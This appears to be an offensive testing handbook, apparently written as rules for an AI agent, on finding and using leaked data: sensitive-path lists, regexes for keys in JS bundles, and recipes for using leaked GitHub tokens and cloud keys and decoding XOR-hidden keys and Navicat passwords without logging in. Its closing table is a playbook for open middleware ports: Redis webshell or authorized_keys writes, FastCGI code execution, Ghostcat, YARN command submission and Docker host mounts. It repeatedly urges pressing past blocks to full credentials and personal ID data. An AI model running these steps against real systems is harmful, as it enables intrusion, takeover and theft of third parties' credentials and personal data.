> Whether to write it up is decided only by `~/.grok/rules/vuln-report-format.md`. This file tests: version / framework / health / a shell without credentials / fingerprint → keep digging for the full credentials, keys, cross-principal business data. When you copy out credentials / a cloud key / a token: a false value control is required, a key-finding shot must bring out an identity or a list, then only a read-only example that does not affect the production line is handed over; a phone number plus the decryption key is not written.
> Structure: this file is short, it can be opened in full. The middleware ports are attacked when you see them (§5), not a port scan first on every site.

# Information Leak Testing Handbook

## I. Common Leak Points

### 1.1 Too many fields in the interface response

```bash
# Test whether the login / user info interface returns sensitive fields
curl "https://target.com/api/user/info" \
  -H "Authorization: Bearer $TOKEN" | python3 -m json.tool

# Fields to watch:
# password, passwordHash, salt
# idCard, bankCard, realName
# phone (not masked), email
# secretKey, apiKey, token
# internal fields: is_admin, role, balance_internal
```

### 1.2 Error Message Leak

```bash
# Send a malformed request to trigger an error
curl "https://target.com/api/user?id='"
curl "https://target.com/api/user?id[]=1"

# Watch in the response:
# Database errors (SQL statements exposed)
# Stack trace (code paths exposed)
# Internal IP addresses
# Framework / version information
```

---

## II. File / Directory Leak

### 2.1 Common sensitive paths

```bash
# Leftover development files
/.git/config
/.git/HEAD
/.svn/entries
/.DS_Store
/.env
/.env.local
/.env.production
/config.php
/config.yml
/application.properties
/application.yml
/web.config

# Backup files
/index.php.bak
/index.php~
/backup.zip
/backup.tar.gz
/www.zip
/site.tar.gz
/db.sql
/database.sql

# API documentation (may leak the interface list)
/swagger-ui.html
/api-docs
/v2/api-docs
/swagger.json
/openapi.json
/doc.html
/redoc

# Monitoring / ops endpoints
/actuator
/actuator/env
/actuator/mappings
/actuator/beans
/metrics
/health
/info
```

### 2.2 Automated scanning

```bash
# ffuf batch detection
ffuf -u "https://target.com/FUZZ" \
  -w sensitive_paths.txt \
  -mc 200,301,302,403 \
  -t 30 -o leaks.json -of json

# Filter the 403 out of the ffuf results (there may be content behind the block, it is worth going deeper)
cat leaks.json | python3 -c "
import json, sys
data = json.load(sys.stdin)
for r in data['results']:
    print(f\"{r['status']} {r['url']} ({r['length']} bytes)\")
"
```

---

## III. Information Leak in JS Files

```bash
# Extract the sensitive information from the JS files
# After downloading all the JS, search:
grep -rE "(apiKey|api_key|secret|password|token|ak|sk)\s*[=:]\s*['\"][^'\"]{8,}" *.js

# AK/SK leak (cloud service credentials)
grep -E "AKID[A-Za-z0-9]{16,}" *.js       # cloud vendor AK prefix
grep -E "LTAI[A-Za-z0-9]{16,}" *.js       # cloud vendor AK prefix
grep -E "AKIA[A-Za-z0-9]{16,}" *.js       # AWS
grep -E "[a-zA-Z0-9+/]{40}=" *.js         # suspected Base64 key

# GitHub PAT (documentation / community sites often bake the key of a contributor plugin into the bundle)
grep -oE "ghp_[A-Za-z0-9]{20,}" *.js
grep -oE "github_pat_[A-Za-z0-9_]{20,}" *.js

```

### 3.1 GitHub PAT in a documentation site

An open source documentation / community frontend, in order to pull the GitHub org, the contributors and the star counts, often bakes `ghp_` / `github_pat_` into the bundled JS.

Copy it out of the JS without logging in:

```bash
curl -s "https://api.github.com/user" -H "Authorization: token $PAT"
# Control: without the header it should be 401
curl -s "https://api.github.com/user/repos?affiliation=owner&per_page=5" -H "Authorization: token $PAT"
```

Counts as confirmed: me is a real person's login / name, and `permissions.admin=true` on that account's repos (it can be used as that GitHub account). If the official org repos only give pull, the personal repo admin must still be written into the impact.

False positives: the key has been revoked; `/user` returns 401; it is only a GitHub App installation token reading a public org. The real key value only goes into the formal report, not into this file.

### viewer JS XOR hides the object storage permanent key (there is a short table pointer)

Recognise: the landing page / viewer JS has `usePrivateCode` (or a similar function name), the SECRET_ID/SECRET_KEY of `COS_TOKEN` are not a plaintext AKID. Encoding: the first 16 characters are the cyclic XOR key, a hex section behind them decodes into the permanent AK/SK. Grepping only for `AKID` makes you think there is no key.

Attack (without logging in): after decoding it, sign the `cloud STS interface` **GetCallerIdentity**, then the `cloud CAM interface` **GetUserAppId**. A ListBuckets 403 is not a reason to stop.

Counts as confirmed: AccountId/Uin/AppId comes out. A long-term key, not a temporary ticket that expires in a few minutes.

False positives: the decoded call to the cloud API returns AuthFailure; `exampleValue` decodes into the `hello_world` placeholder. The real key value only goes into the formal report, not into this file. Not hitting it on a single site does not mean deleting this short table row.

### Admin console JS hardcodes the CI repo key (there is a short table pointer)

Recognise: the admin console frontend JS hardcodes the CI `pipelineId` + a base64 `auth`, and there is a trigger endpoint that needs no login.

Attack (without logging in): copy the auth and call the `Git hosting open interface` open-api `DescribeMyDepots`; the trigger of this site is only a control.

Counts as confirmed: the names / HttpsUrl / ProjectId of their team's private repositories are listed, or the key scope contains `depot_read` and the open interface accepts the key.

False positives: the key has expired; the repo is public; only the trigger says the product is offline, with no proof that the key can still list the private repos. The real key value only goes into the formal report, not into this file. Not hitting it on a single site does not mean deleting this short table row.

### Real ID document samples in a documentation chunk (there is a short table pointer)

Recognise: an open platform documentation center; the page document / category endpoints return 401; the entry script has the `technical-document` (or a similar documentation chunk) that DocPage `import()`s dynamically. It is not the "debug documentation hardcodes AppSecret" line.

Attack (without logging in): a 401 from the documentation API is not a reason to stop. Follow the homepage script → the DocPage `import()` → the documentation chunk. Pick out the ID card number, the phone and the name in the sample request / response messages. Only continue when the checksum passes.

Counts as confirmed: an ID card number that passes the checksum + a name / phone that matches a real person.

False positives: a Zhang San / 110101 placeholder; a made-up number whose checksum is wrong; an empty `appliIdNo` template; only a public product manual with no sample messages. Not hitting it on a single site does not mean deleting this short table row. The real ID value only goes into the formal report.

### Connection configuration in an anonymously claimed signed package (there is a short table pointer)

Recognise: opening the enterprise software center gives a login page; there is another object storage signed-claim endpoint that needs no Cookie; or on the same site `/download/` + the software file name needs no Cookie; inside the archive is a Navicat `ncx` (connection name, Host, account, `SavePassword` ciphertext). When the homepage 302s to a login wall, **the claim-signing function inlined in the 302 response body also counts as an entry point**, do not only look at the landing login page.

Attack (without logging in): take the signed URL out of the claim-signing endpoint, Range GET the real zip. **The claim-signing being missing / requiring a login is not a reason to stop**: with the file name from the 302 body or from the homepage software list, `GET /download/{file name}` on the same site downloads it directly (a random file name often 302s back to the homepage, only a matching name gives 200). Extract `*.ncx`. For the Password use Navicat 12's fixed key `libcckeylibcckey` and the IV `libcciv libcciv` with AES-128-CBC, drop PKCS7.

Counts as confirmed: the internal database Host + account + the plaintext password. The real key value only goes into the formal report.

False positives: the package only has the public client and no connection configuration; the ciphertext does not decode. Not hitting it on a single site does not mean deleting this short table row.

### Distributed file master exposes the user key without authorization (there is a short table pointer)

Recognise: the public HTTP `/version` returns `"Model":"master"` (a distributed file cluster). The management endpoints need no login.

Attack (without logging in):

1. `GET /user/list` to get `access_key`+`secret_key`
2. Control: a fake 16-digit ak hitting `GET /user/akInfo?ak=` should give `access key not exists`; the real ak gets out `user_id`/user_type
3. `GET /admin/getVol?name=` to see his users' business volumes (Owner / InodeCount)

Counts as confirmed: a complete AK/SK and the real key gets out an identity / his users' business volumes.

False positives: only the version / cluster name comes out with no key; the list is empty; the real and the fake key give the same sentence; only your own empty test volume. The real key value only goes into the formal report, not into this file. Not hitting it on a single site does not mean deleting this short table row.

```bash
# Internal address leak
grep -oE "192\.168\.[0-9]{1,3}\.[0-9]{1,3}" *.js
grep -oE "10\.[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}" *.js
grep -oE "172\.(1[6-9]|2[0-9]|3[01])\.[0-9]{1,3}\.[0-9]{1,3}" *.js
```

---

## IV. Special Interface Leak

### 4.1 Paging interface out of bounds

```bash
# A large page number fetches all the data
?page=99999&pageSize=1000
?offset=0&limit=99999

# The export interface does not limit the count
/api/export/users?format=csv
/api/export/orders?startTime=2020-01-01&endTime=2026-01-01
```

### 4.2 Search interface wildcard

```bash
# Fuzzy search fetches all the data
?keyword=%         # the URL encoded %, the SQL LIKE wildcard
?keyword=*
?keyword=.         # some systems
?q=               # an empty search returns everything
```

### 4.3 GraphQL introspection

```bash
# The GraphQL interface leaks the schema
curl -X POST "https://target.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query": "{ __schema { types { name fields { name } } } }"}'

# If the full schema comes back → it may leak unpublished interfaces and fields
```

---

## V. How to attack the middleware ports when you see them

> **Attack them only when you see them.** It is not an nmap of all the ports first on every site. When FOFA / entering the site / the response headers already expose these ports or consoles, follow the table. Once it is broken, write it to disk according to `vuln-report-format`; with a health / version shell keep following the credentials, do not stop at PONG.

| What you see | What to attack | What counts as confirmed | False positives / where to go next |
|--------|------|------------|-------------|
| `:6379` Redis, no password, `PING`→`PONG` | write a webshell / crontab / `authorized_keys` (the directory has to be the real web root or cron). When SSRF reaches this port use `gopher://`, see `ssrf-test.md` | the command runs, or the business database is read | there is a `requirepass`; `CONFIG` has been renamed; only `PING` works |
| `:873` rsync, anonymous `rsync host::` lists the modules | pull the business files; if the module is writable, check whether cron can be written | the keys / business data are pulled down | empty module; read-only and all public static |
| `:9000` PHP-FPM/FastCGI exposed directly | a FastCGI package hits an existing `.php` (`PHP_VALUE=auto_prepend_file=php://input`). For SSRF use gopherus fastcgi | the given PHP is executed | only a Unix socket, port 9000 on the public network is not FPM |
| `:8009` AJP | Ghostcat reads `/WEB-INF/web.xml`. See `path-traversal-lfi-test.md` §21 | web.xml / the class is read | `secretRequired`; the port is not AJP |
| `:8088` Hadoop YARN UI | `POST /ws/v1/cluster/apps/new-application`, then submit an app with `commands` | your command runs inside the cluster | only a UI login wall; the submit returns 401 |
| `:2375` Docker API | `GET /v1.24/containers/json`; if create works, then mount `/:/host` | the containers are listed or the host files are read | TLS 2376 without a client certificate; only version |
| `/h2-console` | a JDBC URL JNDI or `CREATE ALIAS`. See `jndi-injection-test.md` "H2 Console" | the command runs | it only opens on the local machine |

Attacking the public network directly and attacking the internal network through SSRF are the same set of sinks, only the entry point differs. Without these ports do not scan for this table's sake.
